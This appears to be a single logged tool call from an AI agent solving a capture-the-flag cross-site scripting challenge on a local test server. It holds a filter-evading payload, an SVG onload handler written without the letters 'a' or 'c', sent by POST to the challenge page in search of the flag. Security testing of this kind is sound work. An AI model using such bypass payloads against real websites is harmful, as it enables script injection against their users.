# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证完全不含a/c字符的SVG payload是否绕过过滤并触发XSS或返回flag","directly_call_identifier":"xss_no_ac_svg_onload_throw_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"name=\u003csvg/onload=throw('XSS')\u003e","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"next_movements":[{"id":"xss_no_a_payload_bypass","op":"doing"}]}
```

